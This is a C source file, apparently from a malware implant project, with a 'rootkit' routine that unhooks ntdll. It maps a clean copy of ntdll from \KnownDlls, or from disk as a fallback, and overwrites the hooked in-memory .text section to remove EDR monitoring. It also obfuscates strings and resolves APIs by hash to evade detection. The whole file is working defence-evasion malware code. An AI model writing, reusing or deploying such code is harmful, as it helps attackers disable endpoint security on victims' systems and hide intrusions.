#include "zerin.h"

#ifdef _WIN32

#include "rootkit.h"
#include "syscalls.h"
#include <winternl.h>
#include <stdio.h>

typedef BOOL (WINAPI *PFN_VirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);

/*
 * rootkit_unhook_ntdll — replace ntdll .text section with a clean copy
 *
 * Instead of reading ntdll.dll from disk (CreateFileA on
 * C:\Windows\System32\ntdll.dll — a well-known EDR detection signature),
 * we use NtOpenSection on \KnownDlls\ntdll.dll. This reads the
 * kernel-cached section object which is always a pristine copy of the
 * DLL, and avoids file-system I/O that EDRs can intercept.
 *
 * Fallback: if KnownDlls fails (e.g. older Windows), fall back to disk.
 */

/* NT API typedefs — resolved at runtime to avoid import table signatures */
typedef NTSTATUS (NTAPI *pNtOpenSection)(
    PHANDLE SectionHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes
);

typedef NTSTATUS (NTAPI *pNtMapViewOfSection)(
    HANDLE SectionHandle,
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    ULONG_PTR ZeroBits,
    SIZE_T CommitSize,
    PLARGE_INTEGER SectionOffset,
    PSIZE_T ViewSize,
    ULONG InheritDisposition,  /* 1 = ViewShare, 2 = ViewUnmap */
    ULONG AllocationType,
    ULONG Win32Protect
);

typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(
    HANDLE ProcessHandle,
    PVOID BaseAddress
);

typedef NTSTATUS (NTAPI *pNtClose)(HANDLE Handle);

/* Try to map a clean ntdll via \KnownDlls\ section.
 * Returns mapped base (memory-layout, not file-layout) or NULL. */
static LPBYTE map_knowndlls_ntdll(HANDLE *out_section) {
    char ntdll_buf[32];
    obf_decrypt_to(OBF_NTDLL, ntdll_buf, sizeof(ntdll_buf));
    HMODULE hNtdll = GetModuleHandleA(ntdll_buf);
    obf_wipe(ntdll_buf, sizeof(ntdll_buf));
    if (!hNtdll) return NULL;

    pNtOpenSection fnOpen = (pNtOpenSection)GetProcAddress(hNtdll, "NtOpenSection");
    pNtMapViewOfSection fnMap = (pNtMapViewOfSection)GetProcAddress(hNtdll, "NtMapViewOfSection");
    if (!fnOpen || !fnMap) return NULL;

    /* Build OBJECT_ATTRIBUTES for \KnownDlls\ntdll.dll */
    UNICODE_STRING objName;
    objName.Length = (USHORT)(wcslen(L"\\KnownDlls\\ntdll.dll") * sizeof(WCHAR));
    objName.MaximumLength = objName.Length + sizeof(WCHAR);
    objName.Buffer = L"\\KnownDlls\\ntdll.dll";

    OBJECT_ATTRIBUTES oa;
    memset(&oa, 0, sizeof(oa));
    oa.Length = sizeof(oa);
    oa.ObjectName = &objName;

    HANDLE hSection = NULL;
    NTSTATUS status = fnOpen(&hSection, SECTION_MAP_READ, &oa);
    if (status != 0 || !hSection)
        return NULL;

    PVOID baseAddr = NULL;
    SIZE_T viewSize = 0;
    status = fnMap(hSection, GetCurrentProcess(), &baseAddr, 0, 0,
                   NULL, &viewSize, 1 /* ViewShare */, 0, PAGE_READONLY);
    if (status != 0 || !baseAddr) {
        pNtClose fnClose = (pNtClose)GetProcAddress(hNtdll, "NtClose");
        if (fnClose) fnClose(hSection);
        return NULL;
    }

    *out_section = hSection;
    return (LPBYTE)baseAddr;
}

/* Overwrite the .text section of the in-memory ntdll with a clean copy.
 * cleanBase can be either a memory-mapped image (from KnownDlls) or a
 * file buffer (from disk fallback). isMemoryLayout controls whether
 * section data is at VirtualAddress (mapped) or PointerToRawData (file). */
static int overwrite_text_section(LPBYTE ntdllBase, LPBYTE cleanBase, BOOL isMemoryLayout) {
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)cleanBase;
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) return -1;

    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(cleanBase + dosHeader->e_lfanew);
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) return -1;

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeaders);
    for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        if (memcmp(section[i].Name, ".text", 5) == 0) {
            LPVOID textAddr = ntdllBase + section[i].VirtualAddress;
            SIZE_T textSize = section[i].Misc.VirtualSize;
            if (textSize == 0) textSize = section[i].SizeOfRawData;

            /* Source offset depends on layout type */
            DWORD srcOffset = isMemoryLayout
                ? section[i].VirtualAddress
                : section[i].PointerToRawData;
            LPBYTE cleanText = cleanBase + srcOffset;

            PFN_VirtualProtect pVP = RESOLVE_API(HASH_KERNEL32, HASH_VirtualProtect, PFN_VirtualProtect);
            if (!pVP) return -1;
            DWORD oldProtect;
            if (pVP(textAddr, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
                memcpy(textAddr, cleanText, textSize);
                pVP(textAddr, textSize, oldProtect, &oldProtect);
                return 0;
            }
            return -1;
        }
    }
    return -1;
}

int rootkit_unhook_ntdll(void) {
    /* Get the in-memory (possibly hooked) ntdll base via PEB walking */
    LPBYTE ntdllBase = (LPBYTE)get_module_by_hash(HASH_NTDLL);
    if (!ntdllBase) return -1;

    /* === Primary: KnownDlls section mapping (no file I/O, stealthier) === */
    HANDLE hSection = NULL;
    LPBYTE cleanMapped = map_knowndlls_ntdll(&hSection);
    if (cleanMapped) {
        int result = overwrite_text_section(ntdllBase, cleanMapped, TRUE);

        /* Unmap and close */
        char ntdll_buf2[32];
        obf_decrypt_to(OBF_NTDLL, ntdll_buf2, sizeof(ntdll_buf2));
        HMODULE hNtdll = GetModuleHandleA(ntdll_buf2);
        obf_wipe(ntdll_buf2, sizeof(ntdll_buf2));
        pNtUnmapViewOfSection fnUnmap = (pNtUnmapViewOfSection)
            GetProcAddress(hNtdll, "NtUnmapViewOfSection");
        pNtClose fnClose = (pNtClose)GetProcAddress(hNtdll, "NtClose");
        if (fnUnmap) fnUnmap(GetCurrentProcess(), cleanMapped);
        if (fnClose) fnClose(hSection);

#ifdef _DEBUG
        printf("[ROOTKIT] ntdll unhook via KnownDlls: %s\n",
               result == 0 ? "OK" : "FAILED (falling back to disk)");
#endif
        if (result == 0) return 0;
    }

    /* === Fallback: read from disk (compatible with older Windows) === */
    char ntdll_path[64];
    obf_decrypt_to(OBF_NTDLL_PATH, ntdll_path, sizeof(ntdll_path));
    HANDLE hFile = CreateFileA(
        ntdll_path,
        GENERIC_READ, FILE_SHARE_READ, NULL,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    obf_wipe(ntdll_path, sizeof(ntdll_path));
    if (hFile == INVALID_HANDLE_VALUE) return -1;

    DWORD fileSize = GetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE || fileSize == 0) {
        CloseHandle(hFile);
        return -1;
    }

    typedef LPVOID (WINAPI *PFN_VirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL   (WINAPI *PFN_VirtualFree)(LPVOID, SIZE_T, DWORD);
    PFN_VirtualAlloc pVA = RESOLVE_API(HASH_KERNEL32, HASH_VirtualAlloc, PFN_VirtualAlloc);
    PFN_VirtualFree pVF = RESOLVE_API(HASH_KERNEL32, HASH_VirtualFree, PFN_VirtualFree);
    if (!pVA || !pVF) {
        CloseHandle(hFile);
        return -1;
    }

    LPBYTE fileBuffer = (LPBYTE)pVA(NULL, fileSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!fileBuffer) {
        CloseHandle(hFile);
        return -1;
    }

    DWORD bytesRead = 0;
    if (!ReadFile(hFile, fileBuffer, fileSize, &bytesRead, NULL) || bytesRead != fileSize) {
        pVF(fileBuffer, 0, MEM_RELEASE);
        CloseHandle(hFile);
        return -1;
    }
    CloseHandle(hFile);

    int result = overwrite_text_section(ntdllBase, fileBuffer, FALSE);
    pVF(fileBuffer, 0, MEM_RELEASE);
    return result;
}

#endif // _WIN32
